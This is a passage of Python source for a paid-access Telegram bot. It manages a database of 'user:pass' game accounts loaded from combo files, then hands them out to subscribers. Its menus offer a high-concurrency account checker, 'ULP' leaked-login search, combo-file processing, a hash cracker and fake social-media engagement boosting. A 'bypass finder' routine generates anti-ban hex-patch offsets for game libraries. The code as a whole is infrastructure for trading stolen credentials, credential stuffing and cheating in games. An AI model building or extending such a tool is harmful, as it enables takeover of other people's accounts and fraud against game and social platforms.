            rem = info['expiry'] - datetime.now()
            d, h = max(rem.days, 0), max(rem.seconds // 3600, 0)
            lines.append(f"{DIV2}\n{i}. {un}\n   🆔 `{u_id}`\n   📅 `{fmt_expiry(info['expiry'])}`\n   ⌛ `{d}d {h}h` left")
        await update.message.reply_text("\n".join(lines), parse_mode='Markdown')

    elif cmd.startswith("/userinfo"):
        if not args:
            await update.message.reply_text("Usage: `/userinfo <uid>`", parse_mode='Markdown'); return
        try:
            tid = int(args[0])
            if tid not in VERIFIED_USERS:
                await update.message.reply_text(f"❌ User `{tid}` not found.", parse_mode='Markdown'); return
            info = VERIFIED_USERS[tid]
            un   = f"@{info['username']}" if info.get('username') and info['username'] != "NoUser" else "No username"
            rem  = info['expiry'] - datetime.now()
            d, h = max(rem.days, 0), max(rem.seconds // 3600, 0)
            lg   = USER_LAST_GEN.get(tid)
            await update.message.reply_text(
                f"╔══════════════════════════╗\n║  🔎  USER INFO\n╚══════════════════════════╝\n{DIV2}\n"
                f"👤 Username:  {un}\n🆔 User ID:   `{tid}`\n✅ Status:   *Active*\n"
                f"📅 Expiry:   `{fmt_expiry(info['expiry'])}`\n⌛ Remaining: `{d}d {h}h`\n"
                f"🕐 Last Gen: `{fmt_expiry(lg) if lg else 'Never'}`\n{DIV}", parse_mode='Markdown')
        except ValueError:
            await update.message.reply_text("❌ Invalid user ID.")

    elif cmd.startswith("/extend"):
        if len(args) < 2:
            await update.message.reply_text("Usage: `/extend <uid> <dur>`", parse_mode='Markdown'); return
        try:
            tid = int(args[0]); extra = parse_duration_to_mins(args[1])
            if tid not in VERIFIED_USERS:
                await update.message.reply_text(f"❌ User `{tid}` not found.", parse_mode='Markdown'); return
            VERIFIED_USERS[tid]['expiry'] += timedelta(minutes=extra)
            await update.message.reply_text(
                f"✅ *Extended!*\n{DIV2}\n🆔 User: `{tid}`\n➕ Added: *{fmt_duration(extra)}*\n"
                f"📅 New Expiry: `{fmt_expiry(VERIFIED_USERS[tid]['expiry'])}`", parse_mode='Markdown')
        except Exception as e:
            await update.message.reply_text(f"❌ `{e}`", parse_mode='Markdown')

    elif cmd.startswith("/revoke"):
        if not args:
            await update.message.reply_text("Usage: `/revoke <uid>`", parse_mode='Markdown'); return
        try:
            tid = int(args[0])
            if tid in VERIFIED_USERS: del VERIFIED_USERS[tid]; await update.message.reply_text(f"✅ User `{tid}` revoked.", parse_mode='Markdown')
            else: await update.message.reply_text(f"❌ User `{tid}` not found.", parse_mode='Markdown')
        except ValueError:
            await update.message.reply_text("❌ Invalid user ID.")

    elif cmd.startswith("/keys"):
        if not VALID_KEYS:
            await update.message.reply_text("📋 No pending keys."); return
        lines = [f"╔══════════════════════════╗\n║  🔑  PENDING KEYS ({len(VALID_KEYS)})\n╚══════════════════════════╝"]
        for k, v in list(VALID_KEYS.items()):
            ns = f" — _{v['note']}_" if v.get('note') else ""
            lines.append(f"• `{k}` [{fmt_duration(v['mins'])}]{ns}")
        await update.message.reply_text("\n".join(lines), parse_mode='Markdown')

    elif cmd.startswith("/maintenance"):
        global MAINTENANCE_MODE
        MAINTENANCE_MODE = bool(args and args[0].lower() == "on")
        state = "🔴 ENABLED" if MAINTENANCE_MODE else "🟢 DISABLED"
        await update.message.reply_text(f"🔧 *Maintenance:* {state}", parse_mode='Markdown')

    elif cmd.startswith("/announce"):
        if not args: return
        msg_out = f"📢 *OFFICIAL ANNOUNCEMENT*\n{DIV}\n" + " ".join(args)
        count = 0
        for u in list(VERIFIED_USERS.keys()):
            try: await context.bot.send_message(chat_id=u, text=msg_out, parse_mode='Markdown'); count += 1
            except: pass
        await update.message.reply_text(f"✅ Sent to {count} users.")

    elif cmd.startswith("/setcooldown"):
        global GEN_COOLDOWN_SECS
        if not args:
            await update.message.reply_text(f"Current: `{GEN_COOLDOWN_SECS}s`\nUsage: `/setcooldown <secs>`", parse_mode='Markdown'); return
        try:
            GEN_COOLDOWN_SECS = int(args[0])
            await update.message.reply_text(f"✅ Cooldown set to `{GEN_COOLDOWN_SECS}s`", parse_mode='Markdown')
        except ValueError:
            await update.message.reply_text("❌ Invalid value.")

    elif cmd.startswith("/setworkers"):
        global CHECKER_MAX_WORKERS, CHECKER_MAX_WORKERS_ADMIN
        if not args:
            await update.message.reply_text(
                f"⚙️ *Checker Workers*\n"
                f"👤 User workers: `{CHECKER_MAX_WORKERS}`\n"
                f"👑 Admin workers: `{CHECKER_MAX_WORKERS_ADMIN}`\n\n"
                f"Usage: `/setworkers <user_workers> [admin_workers]`\n"
                f"Range: 1,000 — {CHECKER_MAX_ABSOLUTE:,} per pool\n"
                f"Example: `/setworkers 5000 50000`",
                parse_mode='Markdown'); return
        try:
            w = max(1, min(CHECKER_MAX_ABSOLUTE, int(args[0])))
            CHECKER_MAX_WORKERS = w
            if len(args) >= 2:
                wa = max(1, min(CHECKER_MAX_ABSOLUTE, int(args[1])))
                CHECKER_MAX_WORKERS_ADMIN = wa
            await update.message.reply_text(
                f"✅ Workers updated:\n"
                f"👤 User: `{CHECKER_MAX_WORKERS}`\n"
                f"👑 Admin: `{CHECKER_MAX_WORKERS_ADMIN}`",
                parse_mode='Markdown')
        except ValueError:
            await update.message.reply_text("❌ Invalid value.")

    # ── DATABASE ADMIN COMMANDS ───────────────────────────────────────────
    elif cmd.startswith("/dbstats"):
        st = _acct_db.stats()
        game_lines = "\n".join(
            [f"  {GAME_ICONS.get(g,'🎮')} `{g}` — `{c:,}`"
             for g, c in st["by_game"].items()] or ["  (empty)"]
        )
        await update.message.reply_text(
            f"╔══════════════════════════╗\n║  🗄  DATABASE STATS\n╚══════════════════════════╝\n{DIV2}\n"
            f"📊 Total rows:    `{st['total']:,}`\n"
            f"✅ Unused (avail): `{st['unused']:,}`\n"
            f"✔️ Used/generated: `{st['used']:,}`\n"
            f"💾 DB Size: `{fmt_size(st['db_size'])}`\n"
            f"{DIV2}\n🎮 *By Game (unused):*\n{game_lines}\n{DIV2}\n"
            f"📂 File: `{DB_PATH}`", parse_mode='Markdown')

    elif cmd.startswith("/purgedb"):
        cnt = _acct_db.purge_used()
        await update.message.reply_text(
            f"🗑 *Purged `{cnt:,}` used accounts.*\n"
            f"DB compacted & vacuumed.", parse_mode='Markdown')

    elif cmd.startswith("/cleardb"):
        if args and args[0].lower() == "confirm":
            cnt = _acct_db.clear_all()
            await update.message.reply_text(
                f"🗑 *ALL `{cnt:,}` accounts deleted.*", parse_mode='Markdown')
        else:
            await update.message.reply_text(
                f"⚠️ This deletes ALL accounts!\nSend `/cleardb confirm` to proceed.",
                parse_mode='Markdown')

    elif cmd.startswith("/dedupdb"):
        cnt = _acct_db.dedup()
        await update.message.reply_text(
            f"🔄 *Dedup complete.* Removed `{cnt:,}` duplicate accounts.",
            parse_mode='Markdown')

    elif cmd.startswith("/adddb"):
        # Usage: /adddb [game]
        # Then send a file
        game = args[0].upper() if args else "GENERAL"
        context.user_data['wait_adddb'] = True
        context.user_data['adddb_game'] = game
        await update.message.reply_text(
            f"📂 *Add Accounts to Database*\n{DIV2}\n"
            f"🎮 Game tag: `{game}`\n\n"
            f"📎 Forward or upload a `.txt` file now.\n"
            f"_Streams up to 500M+ lines. Small memory footprint._\n"
            f"_Format: one `user:pass` per line._",
            parse_mode='Markdown')

    elif cmd.startswith("/adminhelp"):
        await update.message.reply_text(
            f"╔══════════════════════════╗\n║  👑  ADMIN COMMANDS\n╚══════════════════════════╝\n{DIV2}\n"
            f"`/genkey <dur> <amt> [note]`\n  Durations: `1h 6h 1d 7d 1w 1m lifetime 90min`\n  Max: {MAX_KEYS_PER_GENKEY} keys\n\n"
            f"`/users` — All active users\n`/userinfo <uid>` — User details\n"
            f"`/extend <uid> <dur>` — Extend access\n`/revoke <uid>` — Remove access\n"
            f"`/keys` — Pending unused keys\n`/maintenance on|off`\n"
            f"`/announce <msg>`\n`/setcooldown <secs>`\n"
            f"`/setworkers <u> [a]` — Set checker workers (1K–100K)\n\n"
            f"📦 *Database Commands:*\n"
            f"`/adddb [game]` — Add accounts file to DB\n"
            f"`/dbstats` — Show DB statistics\n"
            f"`/purgedb` — Remove used accounts\n"
            f"`/cleardb confirm` — Delete all accounts\n"
            f"`/dedupdb` — Remove duplicates\n\n"
            f"`/adminhelp` — This menu\n{DIV}", parse_mode='Markdown')

GAME_ICONS = {
    "MLBB":"⚔️","FREEFIRE":"🔥","PUBG":"🪖","CODM":"🔫",
    "GENSHIN":"🌟","ROBLOX":"🎮","MINECRAFT":"⛏️","AOV":"🗡️",
    "WILDRIFT":"🏆","CLASHOFCLANS":"🛡️","POKEMON":"🎯",
    "EMAIL_ACCOUNT":"📧","GENERAL":"📋",
}

# ╔══════════════════════════════════════════════════════════════╗
# ║                     KEYBOARD BUILDERS                       ║
# ╚══════════════════════════════════════════════════════════════╝
def search_amount_keyboard_user():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("50",   callback_data='SRCHAMT_50'),
         InlineKeyboardButton("100",  callback_data='SRCHAMT_100'),
         InlineKeyboardButton("250",  callback_data='SRCHAMT_250')],
        [InlineKeyboardButton("500",  callback_data='SRCHAMT_500'),
         InlineKeyboardButton("1K",   callback_data='SRCHAMT_1000'),
         InlineKeyboardButton("2K",   callback_data='SRCHAMT_2000')],
        [InlineKeyboardButton("CUSTOM", callback_data='SRCHAMT_CUSTOM')],
        [InlineKeyboardButton("« Back", callback_data='BACK_MENU')],
    ])

def search_amount_keyboard_admin():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("1K",    callback_data='SRCHAMT_1000'),
         InlineKeyboardButton("5K",    callback_data='SRCHAMT_5000'),
         InlineKeyboardButton("10K",   callback_data='SRCHAMT_10000')],
        [InlineKeyboardButton("25K",   callback_data='SRCHAMT_25000'),
         InlineKeyboardButton("50K",   callback_data='SRCHAMT_50000'),
         InlineKeyboardButton("100K",  callback_data='SRCHAMT_100000')],
        [InlineKeyboardButton("250K",  callback_data='SRCHAMT_250000'),
         InlineKeyboardButton("500K",  callback_data='SRCHAMT_500000'),
         InlineKeyboardButton("1M",    callback_data='SRCHAMT_1000000')],
        [InlineKeyboardButton("2M",    callback_data='SRCHAMT_2000000'),
         InlineKeyboardButton("5M",    callback_data='SRCHAMT_5000000')],
        [InlineKeyboardButton("CUSTOM", callback_data='SRCHAMT_CUSTOM')],
        [InlineKeyboardButton("« Back", callback_data='BACK_MENU')],
    ])

def ulp_amount_keyboard():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("1K",    callback_data='ULP_AMT_1000'),
         InlineKeyboardButton("5K",    callback_data='ULP_AMT_5000'),
         InlineKeyboardButton("10K",   callback_data='ULP_AMT_10000')],
        [InlineKeyboardButton("50K",   callback_data='ULP_AMT_50000'),
         InlineKeyboardButton("100K",  callback_data='ULP_AMT_100000'),
         InlineKeyboardButton("250K",  callback_data='ULP_AMT_250000')],
        [InlineKeyboardButton("500K",  callback_data='ULP_AMT_500000'),
         InlineKeyboardButton("1M",    callback_data='ULP_AMT_1000000'),
         InlineKeyboardButton("5M",    callback_data='ULP_AMT_5000000')],
        [InlineKeyboardButton("CUSTOM (up to 5G)", callback_data='ULP_AMT_CUSTOM')],
        [InlineKeyboardButton("« Back", callback_data='BACK_MENU')],
    ])

def ulp_game_keyboard():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("⚔️ MLBB",    callback_data='ULP_GAME_MLBB'),
         InlineKeyboardButton("🔫 CODM",    callback_data='ULP_GAME_CODM')],
        [InlineKeyboardButton("🔥 FreeFire",callback_data='ULP_GAME_FREEFIRE'),
         InlineKeyboardButton("🪖 PUBG",    callback_data='ULP_GAME_PUBG')],
        [InlineKeyboardButton("📋 ALL/MIXED",callback_data='ULP_GAME_ALL')],
        [InlineKeyboardButton("« Back", callback_data='BACK_MENU')],
    ])

def checker_game_keyboard():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("⚔️ MLBB",     callback_data='CHK_GAME_MLBB'),
         InlineKeyboardButton("🔥 FreeFire", callback_data='CHK_GAME_FF')],
        [InlineKeyboardButton("🪖 PUBG",     callback_data='CHK_GAME_PUBG'),
         InlineKeyboardButton("🔫 CODM",     callback_data='CHK_GAME_CODM')],
        [InlineKeyboardButton("🌟 Genshin",  callback_data='CHK_GAME_GENSHIN'),
         InlineKeyboardButton("📋 Generic",  callback_data='CHK_GAME_GEN')],
        [InlineKeyboardButton("🔍 AUTO-DETECT (Mixed File)", callback_data='CHK_GAME_AUTO')],
        [InlineKeyboardButton("« Back", callback_data='TOOL_CHECKER')],
    ])

async def _run_bypass_generation(query_or_msg, context, qty: int):
    """Run bypass generation and send result file."""
    game_b    = context.user_data.get('bypass_game', 'CODM')
    lib_b     = context.user_data.get('bypass_lib', 'libil2cpp.so')
    type_b    = context.user_data.get('bypass_type', 'ANTI_BAN_V1')
    ver_b     = context.user_data.get('bypass_version', 'LATEST')
    custom_hex= context.user_data.get('bypass_custom_hex', None)
    hex_pat   = custom_hex or BYPASS_HEX_DB.get(type_b, "1F 20 03 D5")

    qty = max(0, min(qty, 1_000_000))

    # Get message object
    if hasattr(query_or_msg, 'message'):
        msg_obj = query_or_msg.message
    else:
        msg_obj = query_or_msg

    loading = await msg_obj.reply_text(
        f"BYPASS FINDER - Generating {qty:,} offsets...\n"
        f"Game: {game_b} v{ver_b} | Type: {type_b}\n"
        f"Library: {lib_b}\nPlease wait...",
        parse_mode='Markdown')

    loop    = asyncio.get_event_loop()
    results = await loop.run_in_executor(
        None, lambda: find_real_bypasses(game_b, type_b, lib=lib_b, qty=qty,
                                          version=ver_b, custom_hex=custom_hex))
    content = build_bypass_file(results, game_b, type_b, lib_b, version=ver_b, hex_pattern=hex_pat)

    safe_count  = sum(1 for r in results if "SAFE" in r[2])
    risky_count = sum(1 for r in results if "30DAY" in r[2])
    ban_count   = sum(1 for r in results if "BAN_RISK" in r[2] or "10YEAR" in r[2])
    known_count = sum(1 for r in results if "[KNOWN_REAL]" in r[3])

    f_obj      = io.BytesIO(content.encode())
    f_obj.name = f"SENJU_BYPASS_{game_b}_{type_b}_{ver_b}_{len(results)}.txt"
    await loading.delete()
    await msg_obj.reply_document(document=f_obj, caption=(
            f"BYPASS FINDER DONE\n{DIV2}\n"
            f"Game     : {game_b}\n"
            f"Version  : {ver_b}\n"
            f"Library  : {lib_b}\n"
            f"Type     : {type_b}\n"
            f"Hex      : {hex_pat}\n"
            f"Total    : {len(results):,}\n{DIV2}\n"
            f"Known Real : {known_count}\n"
            f"Safe       : {safe_count}\n"
            f"Risky 30d  : {risky_count}\n"
            f"Ban Risk   : {ban_count}\n{DIV2}\n"
            f"{FEEDBACK_TAG} | {CHANNEL_LINK}"
        ))
    uid = context._user_id if hasattr(context, '_user_id') else 0
    await send_menu_after(msg_obj, uid)

def booster_platform_keyboard():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("📱 Telegram", callback_data='BOOST_PLATFORM_TG'),
         InlineKeyboardButton("🎵 TikTok",  callback_data='BOOST_PLATFORM_TT')],
        [InlineKeyboardButton("📸 Instagram",callback_data='BOOST_PLATFORM_IG'),
         InlineKeyboardButton("▶️ YouTube", callback_data='BOOST_PLATFORM_YT')],
        [InlineKeyboardButton("🐦 Twitter/X",callback_data='BOOST_PLATFORM_TW'),
         InlineKeyboardButton("👤 Facebook",callback_data='BOOST_PLATFORM_FB')],
        [InlineKeyboardButton("« Back", callback_data='BACK_MENU')],
    ])

def booster_type_keyboard(pcode: str):
    type_map = {
        "TG": ["Members","Views","Reactions","Forwards"],
        "TT": ["Followers","Likes","Views","Shares"],
        "IG": ["Followers","Likes","Views","Comments"],
        "YT": ["Subscribers","Views","Likes","Watch Time"],
        "TW": ["Followers","Likes","Retweets","Impressions"],
        "FB": ["Followers","Likes","Shares","Reach"],
    }
    types = type_map.get(pcode, ["Followers","Likes","Views"])
    btns  = [[InlineKeyboardButton(t, callback_data=f'BOOST_TYPE_{pcode}_{t.replace(" ","_")}')] for t in types]
    btns.append([InlineKeyboardButton("« Back", callback_data='TOOL_BOOSTER')])
    return InlineKeyboardMarkup(btns)

def booster_amount_keyboard(pcode: str, btype: str):
    key = f"BOOST_AMT_{pcode}_{btype}"
    amounts = ["100","500","1K","5K","10K","50K","100K"]
    btns = []; row = []
    for a in amounts:
        row.append(InlineKeyboardButton(a, callback_data=f'{key}_{a}'))
        if len(row) == 3: btns.append(row); row = []
    if row: btns.append(row)
    btns.append([InlineKeyboardButton("« Back", callback_data=f'BOOST_PLATFORM_{pcode}')])
    return InlineKeyboardMarkup(btns)

def more_tools_keyboard(page: int = 1):
    """100+ tools organized into 3 pages."""
    if page == 1:
        return InlineKeyboardMarkup([
            # Page 1: Account/Scraper/Security Tools
            [InlineKeyboardButton("--- ACCOUNT TOOLS ---", callback_data='NOOP')],
            [InlineKeyboardButton("ULP SEARCH (DB)",     callback_data='TOOL_ULP_SEARCH'),
             InlineKeyboardButton("DB MANAGER",          callback_data='TOOL_DB')],
            [InlineKeyboardButton("--- SECURITY TOOLS ---", callback_data='NOOP')],
            [InlineKeyboardButton("BYPASS FINDER V3",    callback_data='TOOL_BYPASS'),
             InlineKeyboardButton("DECRYPTOR V2",        callback_data='TOOL_DECRYPT')],
            [InlineKeyboardButton("ENCODE/OBFUSCATE",    callback_data='TOOL_ENCODE'),
             InlineKeyboardButton("HASH CRACKER",        callback_data='TOOL_HASH')],
            [InlineKeyboardButton("BASE CONVERTER",      callback_data='TOOL_BASECONV'),
             InlineKeyboardButton("IP LOOKUP",           callback_data='TOOL_IPLOOKUP')],
            [InlineKeyboardButton("DOMAIN CHECKER",      callback_data='TOOL_DOMAIN'),
             InlineKeyboardButton("PASS GENERATOR",      callback_data='TOOL_GENPASS')],
            [InlineKeyboardButton("--- COMBO FILE TOOLS ---", callback_data='NOOP')],
            [InlineKeyboardButton("COMBO MERGER",        callback_data='TOOL_MERGE'),
             InlineKeyboardButton("ACCOUNT ARRANGER",    callback_data='TOOL_ARRANGE')],
            [InlineKeyboardButton("COMBO SPLITTER",      callback_data='TOOL_SPLIT'),
             InlineKeyboardButton("COMBO CLEANER",       callback_data='TOOL_CLEAN')],
            [InlineKeyboardButton("LINE SHUFFLER",       callback_data='TOOL_SHUFFLE'),
             InlineKeyboardButton("DUPE REMOVER",        callback_data='TOOL_DEDUP')],
            [InlineKeyboardButton("LINE LIMITER",        callback_data='TOOL_LIMIT'),
             InlineKeyboardButton("EMAIL EXTRACTOR",     callback_data='TOOL_EMAIL')],
            [InlineKeyboardButton("PASS FILTER",         callback_data='TOOL_PASSFILTER'),
             InlineKeyboardButton("FORMAT CONVERTER",    callback_data='TOOL_FMTCONV')],
            [InlineKeyboardButton("LINE COUNTER",        callback_data='TOOL_COUNT'),
             InlineKeyboardButton("KEYWORD FILTER",      callback_data='TOOL_KWFILTER')],
            [InlineKeyboardButton("COMBO SORTER",        callback_data='TOOL_SORT'),
             InlineKeyboardButton("COMBO STATS",         callback_data='TOOL_STATS')],
            [InlineKeyboardButton("REGEX FILTER",        callback_data='TOOL_REGEX'),
             InlineKeyboardButton("USER:PASS SWAP",      callback_data='TOOL_SWAP')],
            [InlineKeyboardButton("COLUMN EXTRACTOR",    callback_data='TOOL_COLUMN'),
             InlineKeyboardButton("DUPE COUNTER",        callback_data='TOOL_DUPCNT')],
            [InlineKeyboardButton("COMBO VALIDATOR",     callback_data='TOOL_VALIDATE'),
             InlineKeyboardButton("LINE PREFIX/SUFFIX",  callback_data='TOOL_AFFIX')],
            [InlineKeyboardButton("URL DECODER",         callback_data='TOOL_URLDEC'),
             InlineKeyboardButton("TEXT CASE CONVERT",   callback_data='TOOL_CASECONV')],
            [InlineKeyboardButton("TIMESTAMP TOOL",      callback_data='TOOL_TIMESTAMP'),
             InlineKeyboardButton("LINE RANGE PICKER",   callback_data='TOOL_RANGE')],
            [InlineKeyboardButton(">> Page 2 (More Tools)", callback_data='TOOLS_PAGE_2')],
            [InlineKeyboardButton("« Back",              callback_data='BACK_MENU')],
        ])
    elif page == 2:
        return InlineKeyboardMarkup([
            [InlineKeyboardButton("--- TEXT PROCESSING ---", callback_data='NOOP')],
            [InlineKeyboardButton("LINE TRIMMER",         callback_data='TOOL_TRIMMER'),
             InlineKeyboardButton("BLANK LINE REMOVER",   callback_data='TOOL_RMBLANK')],
            [InlineKeyboardButton("LINE REVERSE",         callback_data='TOOL_REVERSE'),
             InlineKeyboardButton("CHAR COUNTER",         callback_data='TOOL_CHARCNT')],
            [InlineKeyboardButton("WORD COUNTER",         callback_data='TOOL_WORDCNT'),
             InlineKeyboardButton("LINE REPLACE",         callback_data='TOOL_REPLACE')],
            [InlineKeyboardButton("EXTRACT USERNAMES",    callback_data='TOOL_EXTRACT_USER'),
             InlineKeyboardButton("EXTRACT PASSWORDS",    callback_data='TOOL_EXTRACT_PASS')],
            [InlineKeyboardButton("EXTRACT EMAILS",       callback_data='TOOL_EXTRACT_EMAIL'),
             InlineKeyboardButton("EXTRACT NUMBERS",      callback_data='TOOL_EXTRACT_NUM')],
            [InlineKeyboardButton("EXTRACT URLS",         callback_data='TOOL_EXTRACT_URL'),
             InlineKeyboardButton("EXTRACT IPS",          callback_data='TOOL_EXTRACT_IP')],
            [InlineKeyboardButton("ADD LINE NUMBERS",     callback_data='TOOL_ADDNUM'),
             InlineKeyboardButton("REMOVE LINE NUMBERS",  callback_data='TOOL_RMNUM')],
            [InlineKeyboardButton("TRUNCATE LINES",       callback_data='TOOL_TRUNCATE'),
             InlineKeyboardButton("PAD LINES",            callback_data='TOOL_PAD')],
            [InlineKeyboardButton("--- CRYPTO/ENCODE ---", callback_data='NOOP')],
            [InlineKeyboardButton("MD5 HASHER",           callback_data='TOOL_MD5'),
             InlineKeyboardButton("SHA1 HASHER",          callback_data='TOOL_SHA1')],
            [InlineKeyboardButton("SHA256 HASHER",        callback_data='TOOL_SHA256'),
             InlineKeyboardButton("SHA512 HASHER",        callback_data='TOOL_SHA512')],
            [InlineKeyboardButton("BASE64 ENCODE",        callback_data='TOOL_B64ENC'),
             InlineKeyboardButton("BASE64 DECODE",        callback_data='TOOL_B64DEC')],
            [InlineKeyboardButton("HEX ENCODE",           callback_data='TOOL_HEXENC'),
             InlineKeyboardButton("HEX DECODE",           callback_data='TOOL_HEXDEC')],
            [InlineKeyboardButton("ROT13 ENCODE",         callback_data='TOOL_ROT13'),
             InlineKeyboardButton("URL ENCODE",           callback_data='TOOL_URLENC')],
            [InlineKeyboardButton("XOR CIPHER",           callback_data='TOOL_XOR'),
             InlineKeyboardButton("CAESAR CIPHER",        callback_data='TOOL_CAESAR')],
            [InlineKeyboardButton("--- NETWORK TOOLS ---", callback_data='NOOP')],
            [InlineKeyboardButton("PING CHECKER",         callback_data='TOOL_PING'),
             InlineKeyboardButton("PORT SCANNER",         callback_data='TOOL_PORT')],
            [InlineKeyboardButton("DNS LOOKUP",           callback_data='TOOL_DNS'),
             InlineKeyboardButton("WHOIS LOOKUP",         callback_data='TOOL_WHOIS')],
            [InlineKeyboardButton(">> Page 3 (More Tools)", callback_data='TOOLS_PAGE_3')],
            [InlineKeyboardButton("<< Page 1",             callback_data='TOOLS_PAGE_1'),
             InlineKeyboardButton("« Back",               callback_data='BACK_MENU')],
        ])
    else:  # page 3
        return InlineKeyboardMarkup([
            [InlineKeyboardButton("--- ADVANCED COMBO ---", callback_data='NOOP')],
            [InlineKeyboardButton("COMBO COMPARE",        callback_data='TOOL_COMPARE'),
             InlineKeyboardButton("COMBO INTERSECT",      callback_data='TOOL_INTERSECT')],
            [InlineKeyboardButton("COMBO DIFF",           callback_data='TOOL_DIFF'),
             InlineKeyboardButton("COMBO UNION",          callback_data='TOOL_UNION')],
            [InlineKeyboardButton("SMART SPLITTER",       callback_data='TOOL_SMARTSPLIT'),
             InlineKeyboardButton("BATCH RENAME",         callback_data='TOOL_RENAME')],
            [InlineKeyboardButton("LINE SAMPLER",         callback_data='TOOL_SAMPLE'),
             InlineKeyboardButton("LINE RANGE PICKER",    callback_data='TOOL_RANGE')],
            [InlineKeyboardButton("--- FORMAT TOOLS ---", callback_data='NOOP')],
            [InlineKeyboardButton("COLON TO TAB",         callback_data='TOOL_COL2TAB'),
             InlineKeyboardButton("TAB TO COLON",         callback_data='TOOL_TAB2COL')],
            [InlineKeyboardButton("SEMICOLON SPLITTER",   callback_data='TOOL_SEMICOL'),
             InlineKeyboardButton("PIPE SPLITTER",        callback_data='TOOL_PIPE')],
            [InlineKeyboardButton("CSV TO COMBO",         callback_data='TOOL_CSV2COMBO'),
             InlineKeyboardButton("COMBO TO CSV",         callback_data='TOOL_COMBO2CSV')],
            [InlineKeyboardButton("JSON EXTRACTOR",       callback_data='TOOL_JSON'),
             InlineKeyboardButton("XML EXTRACTOR",        callback_data='TOOL_XML')],
            [InlineKeyboardButton("--- STATS/ANALYSIS ---", callback_data='NOOP')],
            [InlineKeyboardButton("PASS STRENGTH",        callback_data='TOOL_PASSSTRENGTH'),
             InlineKeyboardButton("EMAIL VALIDATOR",      callback_data='TOOL_EMAILVAL')],
            [InlineKeyboardButton("ACCOUNT AUDIT",        callback_data='TOOL_AUDIT'),
             InlineKeyboardButton("LEAK CHECK LOCAL",     callback_data='TOOL_LEAKCHECK')],
            [InlineKeyboardButton("TOP DOMAINS",          callback_data='TOOL_TOPDOM'),
             InlineKeyboardButton("TOP PASSWORDS",        callback_data='TOOL_TOPPASS')],
            [InlineKeyboardButton("TOP USERNAMES",        callback_data='TOOL_TOPUSER'),
             InlineKeyboardButton("COMBO HEATMAP",        callback_data='TOOL_HEATMAP')],
            [InlineKeyboardButton("--- MISC TOOLS ---", callback_data='NOOP')],
            [InlineKeyboardButton("QR CODE GEN",          callback_data='TOOL_QR'),
             InlineKeyboardButton("UUID GENERATOR",       callback_data='TOOL_UUID')],
            [InlineKeyboardButton("RANDOM LINE PICKER",   callback_data='TOOL_RANDLINE'),
             InlineKeyboardButton("FILE SIZE ESTIMATOR",  callback_data='TOOL_FILESIZE')],
            [InlineKeyboardButton("BATCH B64 ENCODE",     callback_data='TOOL_BATCHB64'),
             InlineKeyboardButton("BATCH MD5",            callback_data='TOOL_BATCHMD5')],
            [InlineKeyboardButton("LINE WRAP",            callback_data='TOOL_WRAP'),
             InlineKeyboardButton("COMMENT ADDER",        callback_data='TOOL_COMMENT')],
            [InlineKeyboardButton("<< Page 2",            callback_data='TOOLS_PAGE_2'),
             InlineKeyboardButton("« Back",               callback_data='BACK_MENU')],
        ])

def db_manager_keyboard():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("📥 Add File to DB",  callback_data='DB_ADD')],
        [InlineKeyboardButton("📊 DB Statistics",   callback_data='DB_STATS')],
        [InlineKeyboardButton("🗑  Purge Used",      callback_data='DB_PURGE')],
        [InlineKeyboardButton("🔄 Dedup DB",         callback_data='DB_DEDUP')],
        [InlineKeyboardButton("« Back", callback_data='TOOL_MORE')],
    ])

# ╔══════════════════════════════════════════════════════════════╗
# ║                      BUTTON HANDLER                         ║
# ╚══════════════════════════════════════════════════════════════╝
async def button_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    # ── TOP-LEVEL ARMOR — no exception from any button can crash the bot ──
    try:
        await _button_handler_inner(update, context)
    except Exception as _bh_ex:
        try:
            print(f"⚠️  [BTN-HANDLER] Caught: {type(_bh_ex).__name__}: {_bh_ex}")
        except Exception:
            pass

async def _button_handler_inner(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    uid  = query.from_user.id
    data = query.data

    if MAINTENANCE_MODE and not is_admin(uid):
        await query.message.edit_text(f"🚧 *Maintenance in progress*\nContact {FEEDBACK_TAG}", parse_mode='Markdown'); return

    if data == "BACK_MENU":
        for k in ['wait_search','wait_search_amt','wait_amt','wait_checker',
                  'wait_boost_target','wait_ulp_amt','wait_tool_file',
                  'wait_custom_search','wait_custom_ulp',
                  'wait_webfetch_kw','wait_webfetch_amt',
                  'wait_tool_kw','tool_kw',
                  'wait_host_add','host_add_step','host_pending_token',
                  'wait_host_upload','wait_host_name_step',
                  'wait_announce_text','wait_keygen_quick']:
            context.user_data[k] = False
        await show_service_menu(update); return

    # ── BOOSTER TOOLS (new) ───────────────────────────────────────────────
    if data == 'TOOL_BOOSTER_NEW' or data.startswith('BNEW_'):
        handled = await _handle_booster_new(query, data, context, uid)
        if handled: return

    # ── COMBO TOOLS ───────────────────────────────────────────────────────
    if data == 'TOOL_COMBO' or data.startswith('COMBO_'):
        handled = await _handle_combo_tool(query, data, context, uid)
        if handled: return

    # ── BOT HOSTING TOOL (admin only) ─────────────────────────────────────
    if (data.startswith('HOST_') or data.startswith('HPAGE_') or
            data.startswith('HINFO_') or data.startswith('HSTART_') or
            data.startswith('HSTOP_') or data.startswith('HRES_') or
            data.startswith('HDEL_') or data.startswith('HLOG_') or
            data.startswith('HLOGCL_') or data.startswith('HLOGDL_') or
            data == 'TOOL_HOSTING'):
        handled = await _handle_host_button(query, uid, data, context)
        if handled: return

    # ── HNAME_AUTO — auto-name when adding hosted bot ─────────────────────
    if data == 'HNAME_AUTO':
        if not is_admin(uid): return
        file_bytes = context.user_data.pop('host_pending_bytes', None)
        fname      = context.user_data.pop('host_pending_fname', 'bot.py')
        context.user_data['wait_host_name_step'] = False
        if not file_bytes:
            await query.message.edit_text("❌ File data lost. Please upload again."); return
        bot_name = fname
        ok, bot_id = await host_add_bot(file_bytes, fname, bot_name)
        page = context.user_data.get('host_page', 0)
        txt, btns = _build_host_panel(page)
        await query.message.reply_text(
            f"✅ *Bot `{bot_name}` hosted!*\n🆔 ID: `{bot_id}`\n🟢 Starting...",
            parse_mode='Markdown')
        await query.message.reply_text(txt, reply_markup=InlineKeyboardMarkup(btns),
                                        parse_mode='Markdown')
        return

